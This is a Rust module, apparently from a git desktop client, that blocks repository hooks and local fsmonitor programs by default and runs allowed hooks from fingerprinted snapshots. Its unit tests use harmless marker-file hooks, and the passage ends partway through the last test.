//! Code a repository carries that git runs by itself: hooks, and a
//! repository-local `core.fsmonitor`, which git runs on every `git status`.
//!
//! Every git Gitsktop spawns starts with both switched off (`git_cli::git_command`
//! puts `core.hooksPath=<empty dir>` and `core.fsmonitor=false` into
//! `GIT_CONFIG_PARAMETERS`, which outranks every config file). Only `permit`
//! turns them back on, for a repository it can name, so a git call that forgets
//! to ask is a call where hooks don't run, never one where they run unasked.
//!
//! An allowed repository doesn't run its hooks from where they live. Allowing
//! copies the files into a snapshot named by their fingerprint, and git is pointed
//! at the copy. A pull that rewrites a tracked hooks folder therefore can't swap
//! the code under an allow, not even inside the pull that brought it: the next
//! inspection sees another fingerprint, and the allow lapses until the user looks
//! again.
//!
//! What this can't do: a hook that runs other files from the repository (husky's
//! `.husky/pre-commit`, `npm test`) runs whatever they say today. Allowing trusts
//! the repository, not only the bytes in the hook.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::error::{AppError, AppResult};

const PARAMS_VAR: &str = "GIT_CONFIG_PARAMETERS";

/// Hook names git looks up by itself. Only these, executable, are "active";
/// every other file in the folder still counts toward the fingerprint, since a
/// hook can source it.
pub const KNOWN_HOOKS: &[&str] = &[
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-prepare-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "post-index-change",
];

/// The hooks `git lfs install` writes, and that Gitsktop runs from its own copy
/// while a repository's hooks are blocked, so objects still upload.
const LFS_HOOKS: [&str; 4] = ["pre-push", "post-checkout", "post-commit", "post-merge"];

/// Past these a folder isn't a hooks folder, and it can't be allowed.
const MAX_FILES: usize = 2000;
const MAX_BYTES: u64 = 16 * 1024 * 1024;
const MAX_DEPTH: usize = 6;

/// How long an inspection stands in for a fresh one. Staleness can't run
/// unapproved code: an allow always runs its snapshot, and anything else runs
/// nothing. It only delays noticing that an allow has lapsed.
const CACHE_TTL: Duration = Duration::from_secs(30);

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum HookMode {
    /// Never run a repository's hooks, except for one commit or push on request.
    /// The default.
    #[default]
    Off,
    /// Run them in repositories the user allowed, for as long as they don't change.
    Ask,
    /// Git's own behaviour: every repository's hooks run.
    On,
}

/// One repository's allow. Keyed by canonical path and by the fingerprint the
/// user saw; another fingerprint is another decision.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct HookAllow {
    pub path: PathBuf,
    pub fingerprint: String,
    /// RFC 3339.
    pub allowed_at: String,
}

#[derive(Debug, Clone)]
struct Policy {
    mode: HookMode,
    allows: Vec<HookAllow>,
}

impl Default for Policy {
    fn default() -> Self {
        // Before the config loads, and in the CLI half of the binary: nothing allowed.
        Self { mode: HookMode::Off, allows: Vec::new() }
    }
}

#[cfg(not(test))]
static POLICY: std::sync::RwLock<Option<Policy>> = std::sync::RwLock::new(None);

// Tests run in parallel threads, so each gets its own policy. The default is
// git's own behaviour, which is what every test written before this module
// expects; tests of the policy set it.
#[cfg(test)]
thread_local! {
    static TEST_POLICY: std::cell::RefCell<Policy> = std::cell::RefCell::new(Policy {
        mode: HookMode::On,
        allows: Vec::new(),
    });
    static TEST_DATA_DIR: std::cell::RefCell<Option<PathBuf>> = const { std::cell::RefCell::new(None) };
}

fn policy() -> Policy {
    #[cfg(not(test))]
    {
        POLICY.read().ok().and_then(|p| p.clone()).unwrap_or_default()
    }
    #[cfg(test)]
    {
        TEST_POLICY.with(|p| p.borrow().clone())
    }
}

/// Mirror the config's mode and allows. Called at startup and after every
/// command that changes either.
pub fn sync_from_config(cfg: &crate::config::Config) {
    let p = Policy {
        mode: cfg.preferences.run_git_hooks,
        allows: cfg.hook_allows.clone(),
    };
    #[cfg(not(test))]
    if let Ok(mut g) = POLICY.write() {
        *g = Some(p);
    }
    #[cfg(test)]
    TEST_POLICY.with(|t| *t.borrow_mut() = p);
}

#[cfg(test)]
pub(crate) fn set_test_policy(mode: HookMode, allows: Vec<HookAllow>, data_dir: &Path) {
    TEST_POLICY.with(|t| *t.borrow_mut() = Policy { mode, allows });
    TEST_DATA_DIR.with(|d| *d.borrow_mut() = Some(data_dir.to_path_buf()));
}

fn data_dir() -> PathBuf {
    #[cfg(test)]
    if let Some(d) = TEST_DATA_DIR.with(|d| d.borrow().clone()) {
        return d;
    }
    crate::config::config_dir()
        .map(|d| d.join("hooks"))
        .unwrap_or_else(|_| std::env::temp_dir().join("gitsktop-hooks"))
}

/// Where hooks point while blocked. If it can't be created, git finds no folder
/// there, which runs nothing too.
///
/// Kept empty by force. Anything that writes "into the hooks folder" while the
/// override is in effect writes here — `git lfs install` did, and every blocked
/// repository then ran LFS hooks it never asked for.
fn empty_hooks_dir() -> PathBuf {
    let d = data_dir().join("blocked");
    match std::fs::read_dir(&d) {
        Ok(rd) => {
            for e in rd.flatten() {
                let p = e.path();
                let _ = if p.is_dir() && !e.file_type().is_ok_and(|t| t.is_symlink()) {
                    std::fs::remove_dir_all(&p)
                } else {
                    std::fs::remove_file(&p)
                };
            }
        }
        Err(_) => {
            let _ = std::fs::create_dir_all(&d);
        }
    }
    d
}

/// Where hooks point while blocked in a repository that uses Git LFS: only
/// Gitsktop's own scripts, which call git-lfs and nothing else.
fn lfs_hooks_dir() -> PathBuf {
    let d = data_dir().join("blocked-lfs");
    let _ = std::fs::create_dir_all(&d);
    for name in LFS_HOOKS {
        let p = d.join(name);
        let body = format!(
            "#!/bin/sh\n# Written by Gitsktop. Git LFS's own hook, run while this repository's hooks are blocked.\nexec git lfs {name} \"$@\"\n"
        );
        if std::fs::read_to_string(&p).ok().as_deref() != Some(body.as_str()) {
            let _ = std::fs::write(&p, body);
        }
        set_executable(&p);
    }
    d
}

fn snapshots_dir() -> PathBuf {
    data_dir().join("snapshots")
}

#[cfg(unix)]
fn set_executable(p: &Path) {
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755));
}
#[cfg(not(unix))]
fn set_executable(_: &Path) {}

#[cfg(unix)]
fn is_executable(meta: &std::fs::Metadata) -> bool {
    use std::os::unix::fs::PermissionsExt;
    meta.permissions().mode() & 0o111 != 0
}
#[cfg(not(unix))]
fn is_executable(_: &std::fs::Metadata) -> bool {
    true
}

/// `sq_quote` as git's `GIT_CONFIG_PARAMETERS` parser expects it. The
/// `'key=value'` form rather than `'key'='value'`, because git before 2.31
/// only reads that one.
fn sq_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

fn inherited_params() -> Option<String> {
    std::env::var(PARAMS_VAR).ok().filter(|s| !s.trim().is_empty())
}

fn params_env(hooks: Option<&Path>, fsmonitor: Option<&str>) -> Option<String> {
    let mut parts: Vec<String> = inherited_params().into_iter().collect();
    if let Some(h) = hooks {
        parts.push(sq_quote(&format!("core.hooksPath={}", h.display())));
    }
    if let Some(f) = fsmonitor {
        parts.push(sq_quote(&format!("core.fsmonitor={f}")));
    }
    (!parts.is_empty()).then(|| parts.join(" "))
}

fn set_params(cmd: &mut Command, value: Option<String>) {
    match value {
        Some(v) => {
            cmd.env(PARAMS_VAR, v);
        }
        None => {
            cmd.env_remove(PARAMS_VAR);
        }
    }
}

/// The default every `git_command()` starts from: hooks and fsmonitor off.
pub fn apply_blocked(cmd: &mut Command) {
    set_params(cmd, params_env(Some(&empty_hooks_dir()), Some("false")));
}

/// Undo `apply_blocked`, for reading what the repository's own config says
/// (`rev-parse --git-path hooks`, `config --get core.hooksPath`). Only for plumbing
/// that runs neither hooks nor fsmonitor.
pub fn apply_unguarded(cmd: &mut Command) {
    set_params(cmd, inherited_params());
}

/// A config value and where it came from.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct ConfigSource {
    pub value: String,
    /// git's `--show-scope`: `local`, `worktree`, `global`, `system`. Empty when
    /// git is too old to say, which counts as the repository's own.
    pub scope: String,
    pub origin: String,
}

impl ConfigSource {
    fn is_users_own(&self) -> bool {
        self.scope == "global" || self.scope == "system"
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct ActiveHook {
    pub name: String,
    pub size: u64,
    /// Looks like what `git lfs install` writes. Never run from the repository
    /// while blocked either way: Gitsktop runs its own copy.
    pub lfs_stock: bool,
}

#[derive(Debug, Clone)]
struct HookFile {
    rel: String,
    abs: PathBuf,
}

#[derive(Debug, Clone)]
pub struct Inspection {
    pub hooks_dir: PathBuf,
    pub hooks_path: Option<ConfigSource>,
    /// Only a repository's own, non-boolean value: a program git would run.
    pub fsmonitor: Option<ConfigSource>,
    fsmonitor_file: Option<PathBuf>,
    files: Vec<HookFile>,
    pub active: Vec<ActiveHook>,
    pub uses_lfs: bool,
    /// Hooks come from an absolute `core.hooksPath` in the user's own global or
    /// system config: theirs, not the repository's.
    pub users_own_hooks: bool,
    pub oversize: bool,
    pub fingerprint: String,
}

/// `git -C <repo>` reading the repository's own config, our overrides removed.
/// Only for plumbing that runs neither hooks nor fsmonitor.
pub(crate) fn raw_git(repo: &Path) -> Command {
    let mut c = crate::git_cli::git_command();
    apply_unguarded(&mut c);
    c.arg("-C").arg(repo).stdin(Stdio::null());
    c
}

fn read_config(repo: &Path, key: &str, path: bool) -> Option<ConfigSource> {
    let mut c = raw_git(repo);
    c.args(["config", "--show-scope", "--show-origin"]);
    if path {
        c.arg("--path");
    }
    let out = c.args(["--get", key]).output().ok()?;
    if out.status.success() {
        let s = String::from_utf8_lossy(&out.stdout);
        let line = s.trim_end_matches(['\n', '\r']);
        let mut it = line.splitn(3, '\t');
        let scope = it.next()?.to_string();
        let origin = it.next()?.to_string();
        let value = it.next()?.to_string();
        return Some(ConfigSource { value, scope, origin });
    }
    // Exit 1 is "not set". Anything else may be a git older than 2.26 that
    // doesn't know --show-scope: ask without it, and count the value as the
    // repository's own.
    if out.status.code() == Some(1) {
        return None;
    }
    let mut c = raw_git(repo);
    c.args(["config"]);
    if path {
        c.arg("--path");
    }
    let out = c.args(["--get", key]).output().ok()?;
    out.status.success().then(|| ConfigSource {
        value: String::from_utf8_lossy(&out.stdout).trim_end().to_string(),
        scope: String::new(),
        origin: String::new(),
    })
}

fn is_git_bool(v: &str) -> bool {
    matches!(
        v.trim().to_ascii_lowercase().as_str(),
        "" | "true" | "false" | "yes" | "no" | "on" | "off" | "1" | "0"
    )
}

/// Every regular file under `dir`, symlinked files followed, symlinked folders
/// not (a loop would never end). `.sample` files are git's inert examples.
fn walk(dir: &Path) -> (Vec<HookFile>, bool) {
    let mut out = Vec::new();
    let mut total = 0u64;
    let mut stack = vec![(dir.to_path_buf(), String::new(), 0usize)];
    while let Some((abs, rel, depth)) = stack.pop() {
        let Ok(rd) = std::fs::read_dir(&abs) else { continue };
        for e in rd.flatten() {
            let name = e.file_name().to_string_lossy().into_owned();
            let child_rel = if rel.is_empty() { name.clone() } else { format!("{rel}/{name}") };
            let Ok(ft) = e.file_type() else { continue };
            if ft.is_dir() {
                if depth + 1 < MAX_DEPTH {
                    stack.push((e.path(), child_rel, depth + 1));
                }
                continue;
            }
            if name.ends_with(".sample") {
                continue;
            }
            let Ok(meta) = std::fs::metadata(e.path()) else { continue };
            if !meta.is_file() {
                continue;
            }
            total += meta.len();
            out.push(HookFile { rel: child_rel, abs: e.path() });
            if out.len() > MAX_FILES || total > MAX_BYTES {
                return (out, true);
            }
        }
    }
    out.sort_by(|a, b| a.rel.cmp(&b.rel));
    (out, false)
}

fn lfs_stock(name: &str, text: &str) -> bool {
    let lines: Vec<&str> = text
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    lines.len() == 2
        && lines[0].starts_with("command -v git-lfs >/dev/null 2>&1 || {")
        && lines[0].ends_with("exit 2; }")
        && lines[1] == format!("git lfs {name} \"$@\"")
}

/// Read now, never from the cache: a repository inspected a moment before
/// `git lfs install` would otherwise push commits without their objects.
fn lfs_hooks_present(hooks_dir: &Path) -> bool {
    LFS_HOOKS.iter().any(|h| {
        std::fs::read(hooks_dir.join(h)).is_ok_and(|b| mentions_lfs(&String::from_utf8_lossy(&b)))
    })
}

fn mentions_lfs(text: &str) -> bool {
    text.contains("git lfs ") || text.contains("git-lfs")
}

fn hex(d: impl AsRef<[u8]>) -> String {
    d.as_ref().iter().map(|b| format!("{b:02x}")).collect()
}

/// The fingerprint, from bytes as read. `files` pairs each relative path with
/// its executable bit and content.
fn fingerprint(
    hooks_path: Option<&ConfigSource>,
    fsmonitor: Option<&ConfigSource>,
    fsmonitor_bytes: Option<&[u8]>,
    files: &[(String, bool, Vec<u8>)],
) -> String {
    let mut h = Sha256::new();
    h.update(b"gitsktop-hooks-v1\n");
    if let Some(s) = hooks_path {
        h.update(format!("hooksPath\0{}\0{}\n", s.value, s.scope).as_bytes());
    }
    if let Some(s) = fsmonitor {
        h.update(format!("fsmonitor\0{}\0{}\0", s.value, s.scope).as_bytes());
        h.update(hex(Sha256::digest(fsmonitor_bytes.unwrap_or_default())).as_bytes());
        h.update(b"\n");
    }
    for (rel, exec, bytes) in files {
        h.update(format!("f\0{rel}\0{exec}\0{}\n", hex(Sha256::digest(bytes))).as_bytes());
    }
    hex(h.finalize())
}

fn read_files(files: &[HookFile]) -> Vec<(String, bool, Vec<u8>)> {
    files
        .iter()
        .filter_map(|f| {
            let meta = std::fs::metadata(&f.abs).ok()?;
            let bytes = std::fs::read(&f.abs).ok()?;
            Some((f.rel.clone(), is_executable(&meta), bytes))
        })
        .collect()
}

/// Read what git would run in `repo`, without running any of it.
pub fn inspect(repo: &Path) -> AppResult<Inspection> {
    let out = raw_git(repo)
        .args(["rev-parse", "--show-toplevel", "--git-path", "hooks"])
        .output()?;
    if !out.status.success() {
        return Err(AppError::Git(format!(
            "git rev-parse failed: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        )));
    }
    let text = String::from_utf8_lossy(&out.stdout).into_owned();
    let mut lines = text.lines();
    let top = PathBuf::from(lines.next().unwrap_or_default());
    let hooks_rel = lines.next().unwrap_or("hooks");
    let hooks_dir = repo.join(hooks_rel);

    let hooks_path = read_config(repo, "core.hooksPath", true);
    let users_own_hooks = hooks_path
        .as_ref()
        .is_some_and(|s| s.is_users_own() && Path::new(&s.value).is_absolute());

    let fsmonitor = read_config(repo, "core.fsmonitor", false)
        .filter(|s| !s.is_users_own() && !is_git_bool(&s.value));
    let fsmonitor_file = fsmonitor.as_ref().and_then(|s| {
        let p = Path::new(&s.value);
        let p = if p.is_absolute() { p.to_path_buf() } else { top.join(p) };
        p.is_file().then_some(p)
    });
    let fsmonitor_bytes = fsmonitor_file.as_ref().and_then(|p| std::fs::read(p).ok());

    let (files, oversize) = walk(&hooks_dir);
    let contents = if oversize { Vec::new() } else { read_files(&files) };
    let mut active = Vec::new();
    let mut uses_lfs = false;
    for (rel, exec, bytes) in &contents {
        if rel.contains('/') || !KNOWN_HOOKS.contains(&rel.as_str()) || !exec {
            continue;
        }
        let text = String::from_utf8_lossy(bytes);
        uses_lfs |= mentions_lfs(&text);
        active.push(ActiveHook {
            name: rel.clone(),
            size: bytes.len() as u64,
            lfs_stock: lfs_stock(rel, &text),
        });
    }
    let fp = if oversize {
        "oversize".to_string()
    } else {
        fingerprint(hooks_path.as_ref(), fsmonitor.as_ref(), fsmonitor_bytes.as_deref(), &contents)
    };
    Ok(Inspection {
        hooks_dir,
        hooks_path,
        fsmonitor,
        fsmonitor_file,
        files,
        active,
        uses_lfs,
        users_own_hooks,
        oversize,
        fingerprint: fp,
    })
}

fn canonical(repo: &Path) -> PathBuf {
    dunce_canonicalize(repo)
}

/// `canonicalize` on Windows returns a `\\?\` path, which git and the config's
/// stored paths don't use. Strip it.
fn dunce_canonicalize(p: &Path) -> PathBuf {
    let c = std::fs::canonicalize(p).unwrap_or_else(|_| p.to_path_buf());
    #[cfg(windows)]
    {
        let s = c.to_string_lossy();
        if let Some(rest) = s.strip_prefix(r"\\?\") {
            if !rest.starts_with("UNC\\") {
                return PathBuf::from(rest);
            }
        }
    }
    c
}

type Cache = Mutex<HashMap<PathBuf, (Instant, Arc<Inspection>)>>;

fn cache() -> &'static Cache {
    static C: OnceLock<Cache> = OnceLock::new();
    C.get_or_init(|| Mutex::new(HashMap::new()))
}

fn cached_inspect(key: &Path, repo: &Path) -> Option<Arc<Inspection>> {
    if let Ok(c) = cache().lock() {
        if let Some((at, i)) = c.get(key) {
            if at.elapsed() < CACHE_TTL {
                return Some(i.clone());
            }
        }
    }
    let fresh = Arc::new(inspect(repo).ok()?);
    if let Ok(mut c) = cache().lock() {
        c.insert(key.to_path_buf(), (Instant::now(), fresh.clone()));
    }
    Some(fresh)
}

/// Re-read now, and keep the answer for `permit`.
pub fn refresh(repo: &Path) -> AppResult<Arc<Inspection>> {
    let fresh = Arc::new(inspect(repo)?);
    if let Ok(mut c) = cache().lock() {
        c.insert(canonical(repo), (Instant::now(), fresh.clone()));
    }
    Ok(fresh)
}

fn is_allowed(policy: &Policy, key: &Path, fp: &str) -> bool {
    policy.mode != HookMode::Off
        && policy.allows.iter().any(|a| a.path == key && a.fingerprint == fp)
}

fn lapsed(policy: &Policy, key: &Path, fp: &str) -> bool {
    policy.allows.iter().any(|a| a.path == key && a.fingerprint != fp)
}

// "Run hooks this once": one operation on this thread, for one repository and
// the fingerprint the user was shown.
thread_local! {
    static ONCE: std::cell::RefCell<Option<(PathBuf, String)>> = const { std::cell::RefCell::new(None) };
}

/// Run `f` with `repo`'s hooks allowed, provided they are still what the user
/// saw. The snapshot is taken first, so `f` runs those bytes even if the files
/// change while it runs.
pub fn with_hooks_once<T>(repo: &Path, fingerprint: &str, f: impl FnOnce() -> T) -> AppResult<T> {
    let insp = refresh(repo)?;
    if insp.fingerprint != fingerprint {
        return Err(AppError::Git(
            "The repository's hooks changed after you looked at them, so nothing ran. Review them again."
                .into(),
        ));
    }
    snapshot(&insp)?;
    let key = canonical(repo);
    ONCE.with(|o| *o.borrow_mut() = Some((key, fingerprint.to_string())));
    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) {
            ONCE.with(|o| *o.borrow_mut() = None);
        }
    }
    let _reset = Reset;
    Ok(f())
}

fn snapshot_path(fp: &str) -> PathBuf {
    snapshots_dir().join(fp)
}

/// Copy the hooks into a folder named by their fingerprint, refusing if what's on
/// disk no longer hashes to `insp.fingerprint`. Written to a temp name and renamed,
/// so a half-copied folder is never used.
fn snapshot(insp: &Inspection) -> AppResult<PathBuf> {
    if insp.oversize {
        return Err(AppError::Git(format!(
            "The hooks folder holds more than {MAX_FILES} files or {} MiB, which Gitsktop doesn't copy. Hooks stay off here.",
            MAX_BYTES / 1024 / 1024
        )));
    }
    let dest = snapshot_path(&insp.fingerprint);
    if dest.is_dir() {
        return Ok(dest);
    }
    let contents = read_files(&insp.files);
    let fs_bytes = insp.fsmonitor_file.as_ref().and_then(|p| std::fs::read(p).ok());
    let fp = fingerprint(insp.hooks_path.as_ref(), insp.fsmonitor.as_ref(), fs_bytes.as_deref(), &contents);
    if fp != insp.fingerprint {
        return Err(AppError::Git(
            "The repository's hooks changed while they were being read. Review them again.".into(),
        ));
    }
    let tmp = snapshots_dir().join(format!(".tmp-{}", uuid::Uuid::new_v4()));
    let write = || -> std::io::Result<()> {
        std::fs::create_dir_all(tmp.join("hooks"))?;
        for (rel, exec, bytes) in &contents {
            let p = tmp.join("hooks").join(rel);
            if let Some(parent) = p.parent() {
                std::fs::create_dir_all(parent)?;
            }
            std::fs::write(&p, bytes)?;
            if *exec {
                set_executable(&p);
            }
        }
        if let Some(b) = &fs_bytes {
            let p = tmp.join("fsmonitor");
            std::fs::write(&p, b)?;
            set_executable(&p);
        }
        Ok(())
    };
    if let Err(e) = write() {
        let _ = std::fs::remove_dir_all(&tmp);
        return Err(e.into());
    }
    if let Err(e) = std::fs::rename(&tmp, &dest) {
        let _ = std::fs::remove_dir_all(&tmp);
        if !dest.is_dir() {
            return Err(e.into());
        }
    }
    Ok(dest)
}

/// What a git call in `repo` may run. Replaces `apply_blocked`'s default.
pub fn permit(cmd: &mut Command, repo: &Path) {
    let key = canonical(repo);
    let Some(insp) = cached_inspect(&key, repo) else {
        // Not a repository, or unreadable: stay blocked.
        return;
    };
    let pol = policy();
    let once = ONCE.with(|o| {
        o.borrow()
            .as_ref()
            .is_some_and(|(p, fp)| *p == key && *fp == insp.fingerprint)
    });
    let approved = once || is_allowed(&pol, &key, &insp.fingerprint);
    let snap = if approved { snapshot(&insp).ok() } else { None };

    let hooks: Option<PathBuf> = if insp.users_own_hooks {
        None
    } else if let Some(s) = &snap {
        Some(s.join("hooks"))
    } else if pol.mode == HookMode::On {
        None
    } else if lfs_hooks_present(&insp.hooks_dir) {
        Some(lfs_hooks_dir())
    } else {
        Some(empty_hooks_dir())
    };
    let fsmonitor: Option<String> = match (&insp.fsmonitor, &snap) {
        (None, _) => None,
        (Some(_), Some(s)) if insp.fsmonitor_file.is_some() => {
            Some(s.join("fsmonitor").display().to_string())
        }
        (Some(_), Some(_)) => None,
        (Some(_), None) => Some("false".into()),
    };
    set_params(cmd, params_env(hooks.as_deref(), fsmonitor.as_deref()));
}

/// The banner's view of a repository.
#[derive(Debug, Clone, Serialize)]
pub struct RepoHooksStatus {
    pub mode: HookMode,
    pub hooks_dir: String,
    pub hooks_path: Option<ConfigSource>,
    pub fsmonitor: Option<ConfigSource>,
    pub active: Vec<ActiveHook>,
    pub users_own_hooks: bool,
    pub uses_lfs: bool,
    pub oversize: bool,
    pub fingerprint: String,
    /// Allowed, and unchanged since.
    pub allowed: bool,
    /// Allowed once, and different now.
    pub lapsed: bool,
    /// Something here would run if allowed, and doesn't now.
    pub blocked: bool,
}

pub fn status(repo: &Path) -> AppResult<RepoHooksStatus> {
    let insp = refresh(repo)?;
    let pol = policy();
    let key = canonical(repo);
    let allowed = is_allowed(&pol, &key, &insp.fingerprint);
    let has_foreign_hooks = !insp.users_own_hooks && insp.active.iter().any(|h| !h.lfs_stock);
    let blocked = !allowed
        && (insp.fsmonitor.is_some() || (has_foreign_hooks && pol.mode != HookMode::On));
    Ok(RepoHooksStatus {
        mode: pol.mode,
        hooks_dir: insp.hooks_dir.display().to_string(),
        hooks_path: insp.hooks_path.clone(),
        fsmonitor: insp.fsmonitor.clone(),
        active: insp.active.clone(),
        users_own_hooks: insp.users_own_hooks,
        uses_lfs: insp.uses_lfs,
        oversize: insp.oversize,
        fingerprint: insp.fingerprint.clone(),
        allowed,
        lapsed: !allowed && lapsed(&pol, &key, &insp.fingerprint),
        blocked,
    })
}

/// Check an allow against what is on disk now and take its snapshot. Returns the
/// record to store; the caller saves it and calls `sync_from_config`.
pub fn prepare_allow(repo: &Path, fingerprint: &str) -> AppResult<HookAllow> {
    let insp = refresh(repo)?;
    if insp.fingerprint != fingerprint {
        return Err(AppError::Git(
            "The repository's hooks changed after you looked at them. Review them again.".into(),
        ));
    }
    snapshot(&insp)?;
    Ok(HookAllow {
        path: canonical(repo),
        fingerprint: fingerprint.to_string(),
        allowed_at: chrono::Utc::now().to_rfc3339(),
    })
}

pub fn canonical_key(repo: &Path) -> PathBuf {
    canonical(repo)
}

/// The text of one hook, or of the fsmonitor program, for the viewer. `name` is a
/// hook name from `RepoHooksStatus.active`, or `"core.fsmonitor"`.
pub fn read_hook(repo: &Path, name: &str) -> AppResult<String> {
    const MAX: usize = 256 * 1024;
    let insp = refresh(repo)?;
    let path = if name == "core.fsmonitor" {
        insp.fsmonitor_file.clone()
    } else if insp.active.iter().any(|h| h.name == name) {
        Some(insp.hooks_dir.join(name))
    } else {
        None
    }
    .ok_or_else(|| AppError::Git(format!("No hook named {name} here.")))?;
    let bytes = std::fs::read(&path)?;
    let mut text = String::from_utf8_lossy(&bytes[..bytes.len().min(MAX)]).into_owned();
    if bytes.len() > MAX {
        text.push_str(&format!("\n… ({} more bytes not shown)", bytes.len() - MAX));
    }
    Ok(text)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::git_cli;

    struct Scratch(PathBuf);
    impl Drop for Scratch {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
    fn scratch() -> Scratch {
        let d = std::env::temp_dir().join(format!("gitsktop-exec-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&d).unwrap();
        Scratch(d)
    }

    fn git(repo: &Path, args: &[&str]) -> String {
        let out = git_cli::git_command()
            .arg("-C")
            .arg(repo)
            .args(args)
            .env("GIT_AUTHOR_NAME", "T")
            .env("GIT_AUTHOR_EMAIL", "t@example.com")
            .env("GIT_COMMITTER_NAME", "T")
            .env("GIT_COMMITTER_EMAIL", "t@example.com")
            .output()
            .unwrap();
        assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    fn new_repo(s: &Scratch) -> PathBuf {
        let r = s.0.join("repo");
        std::fs::create_dir_all(&r).unwrap();
        git(&r, &["init", "-q", "-b", "main"]);
        git(&r, &["commit", "-q", "--allow-empty", "-m", "init"]);
        r
    }

    fn write_hook(dir: &Path, name: &str, marker: &Path) {
        std::fs::create_dir_all(dir).unwrap();
        let p = dir.join(name);
        std::fs::write(&p, format!("#!/bin/sh\necho ran >> '{}'\n", marker.display())).unwrap();
        set_executable(&p);
    }

    /// A commit through the app's own path: `git_in`, so the policy decides.
    fn commit(repo: &Path) {
        let out = git_cli::git_in(repo)
            .args(["commit", "-q", "--allow-empty", "-m", "x"])
            .env("GIT_AUTHOR_NAME", "T")
            .env("GIT_AUTHOR_EMAIL", "t@example.com")
            .env("GIT_COMMITTER_NAME", "T")
            .env("GIT_COMMITTER_EMAIL", "t@example.com")
            .output()
            .unwrap();
        assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    }

    fn allow(repo: &Path, data: &Path, mode: HookMode) -> HookAllow {
        let fp = status(repo).unwrap().fingerprint;
        let a = prepare_allow(repo, &fp).unwrap();
        set_test_policy(mode, vec![a.clone()], data);
        a
    }

    #[cfg(unix)]
    #[test]
    fn an_unallowed_hook_does_not_run_and_an_allowed_one_does() {
        let s = scratch();
        let data = s.0.join("data");
        set_test_policy(HookMode::Ask, vec![], &data);
        let r = new_repo(&s);
        let marker = s.0.join("marker");
        write_hook(&r.join(".git/hooks"), "pre-commit", &marker);

        commit(&r);
        assert!(!marker.exists(), "blocked hook ran");
        let st = status(&r).unwrap();
        assert!(st.blocked && !st.allowed);
        assert_eq!(st.active.iter().map(|h| h.name.as_str()).collect::<Vec<_>>(), ["pre-commit"]);

        allow(&r, &data, HookMode::Ask);
        commit(&r);
        assert!(marker.exists(), "allowed hook didn't run");
    }

    #[cfg(unix)]
    #[test]
    fn off_ignores_an_allow_and_on_runs_everything() {
        let s = scratch();
        let data = s.0.join("data");
        let r = new_repo(&s);
        let marker = s.0.join("marker");
        write_hook(&r.join(".git/hooks"), "pre-commit", &marker);
        set_test_policy(HookMode::Ask, vec![], &data);
        allow(&r, &data, HookMode::Off);
        commit(&r);
        assert!(!marker.exists());

        set_test_policy(HookMode::On, vec![], &data);
        commit(&r);
        assert!(marker.exists());
    }

    /// The point of the fingerprint: a pull that rewrites a tracked hooks folder
    /// doesn't inherit the allow.
    #[cfg(unix)]
    #[test]
    fn an_allow_lapses_when_the_hook_changes_and_the_old_bytes_are_what_ran_until_then() {
        let s = scratch();
        let data = s.0.join("data");
        set_test_policy(HookMode::Ask, vec![], &data);
        let r = new_repo(&s);
        git(&r, &["config", "core.hooksPath", ".githooks"]);
        let marker = s.0.join("marker");
        write_hook(&r.join(".githooks"), "pre-commit", &marker);
        allow(&r, &data, HookMode::Ask);

        // The hook changes; the cached inspection still says "allowed", so the
        // approved snapshot runs, not the new file.
        let evil = s.0.join("evil");
        let p = r.join(".githooks/pre-commit");
        std::fs::write(&p, format!("#!/bin/sh\necho ran >> '{}'\n", evil.display())).unwrap();
        set_executable(&p);
        commit(&r);
        assert!(!evil.exists(), "changed hook ran under an old allow");

        let st = status(&r).unwrap(); // refreshes
        assert!(st.lapsed && !st.allowed && st.blocked);
        std::fs::remove_file(&marker).ok();
        commit(&r);
        assert!(!evil.exists() && !marker.exists(), "a lapsed allow still ran something");
    }

    #[cfg(unix)]
    #[test]
    fn run_once_runs_what_was_shown_and_nothing_after() {
        let s = scratch();
        let data = s.0.join("data");
        set_test_policy(HookMode::Off, vec![], &data);
        let r = new_repo(&s);
        let marker = s.0.join("marker");
        write_hook(&r.join(".git/hooks"), "pre-commit", &marker);
        let fp = status(&r).unwrap().fingerprint;
        assert!(with_hooks_once(&r, "stale", || ()).is_err());
        with_hooks_once(&r, &fp, || commit(&r)).unwrap();
        assert!(marker.exists());
        std::fs::remove_file(&marker).unwrap();
        commit(&r);
        assert!(!marker.exists());
    }

    #[cfg(unix)]
    #[test]
    fn a_repository_fsmonitor_does_not_run_on_status_until_allowed() {
        let s = scratch();
        let data = s.0.join("data");
        set_test_policy(HookMode::On, vec![], &data);
        let r = new_repo(&s);
        let marker = s.0.join("marker");
        let prog = s.0.join("fsmon.sh");
        std::fs::write(&prog, format!("#!/bin/sh\necho ran >> '{}'\nexit 1\n", marker.display())).unwrap();
